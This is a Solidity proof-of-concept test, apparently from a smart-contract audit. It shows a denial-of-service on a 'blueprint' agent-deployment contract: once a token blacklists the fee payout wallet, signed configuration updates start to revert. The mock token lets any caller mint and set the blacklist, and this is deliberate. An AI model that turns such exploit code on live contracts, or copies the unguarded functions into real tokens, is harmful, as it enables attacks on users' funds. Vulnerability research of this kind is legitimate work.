// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract BlacklistToken_9120_L01_r3 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(address => bool) public blacklisted;
    uint256 public totalSupply;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function setBlacklisted(address who, bool value) external {
        blacklisted[who] = value;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        return transferFrom(msg.sender, to, amount);
    }

    function transferFrom(address from, address to, uint256 amount) public returns (bool) {
        require(!blacklisted[from] && !blacklisted[to], "USDC: blacklisted");
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Exploit_9120_L01_r3 is ExhibitHarness {
    BlacklistToken_9120_L01_r3 internal token;
    address internal victim;
    address internal attacker = address(0xBAD);
    address internal normalWorker = address(0x1234);
    address internal relayer = address(0xCAFE);
    address internal feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    uint256 internal constant VICTIM_PK = 0xB0B;
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER_URL = "server";
    string internal constant CONFIG = "config";
    string internal constant SIG_SERVER = "app.crestal.network";

    bytes32 internal project1;
    bytes32 internal project2;
    bytes32 internal project3;
    bytes32 internal req1;
    bytes32 internal req2;
    bytes32 internal req3;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);
        _impact("dos_blocked", 1);

        victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        token = new BlacklistToken_9120_L01_r3();
        _measureToken(address(token));

        _setupPaymentAndRequests();
        _beforeProbe();
        _attack();
        _afterProbe();
    }

    function _setupPaymentAndRequests() internal {
        blueprint.addPaymentAddress(address(token));
        blueprint.setUpdateCreateAgentTokenCost(address(token), 100e18);

        token.mint(victim, 1000e18);
        vm.prank(victim);
        token.approve(address(blueprint), type(uint256).max);

        project1 = keccak256("project1");
        project2 = keccak256("project2");
        project3 = keccak256("project3");

        vm.startPrank(victim);
        req1 = blueprint.createAgentWithToken(project1, PROPOSAL, address(0), SERVER_URL, address(token));
        req2 = blueprint.createAgentWithToken(project2, PROPOSAL, address(0), SERVER_URL, address(token));
        req3 = blueprint.createAgentWithToken(project3, PROPOSAL, address(0), SERVER_URL, address(token));
        vm.stopPrank();
    }

    function _beforeProbe() internal {
        // normal worker picks up request 1 and request 2
        vm.startPrank(normalWorker);
        blueprint.submitDeploymentRequest(project1, req1);
        blueprint.submitDeploymentRequest(project2, req2);
        vm.stopPrank();

        bytes memory sig = _signUpdate(project1);
        vm.prank(relayer);
        bool ok = _probe(
            "updateConfigWithSig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(token),
                project1,
                req1,
                CONFIG,
                sig
            )
        );
        assertTrue(ok, "before probe failed");
    }

    function _attack() internal {
        // attacker registers as worker and grabs the open request 3
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");
        blueprint.submitDeploymentRequest(project3, req3);
        // the payout recipient of the update fee gets blacklisted
        token.setBlacklisted(feeWallet, true);
        vm.stopPrank();
    }

    function _afterProbe() internal {
        // fresh signed update for request 2 (picked by normal worker) must now revert
        bytes memory sig = _signUpdate(project2);
        vm.prank(relayer);
        bool ok = _probe(
            "updateConfigWithSig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(token),
                project2,
                req2,
                CONFIG,
                sig
            )
        );
        assertFalse(ok, "update should be blocked by blacklisted fee payout recipient");
    }

    function _signUpdate(bytes32 projectId) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SIG_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
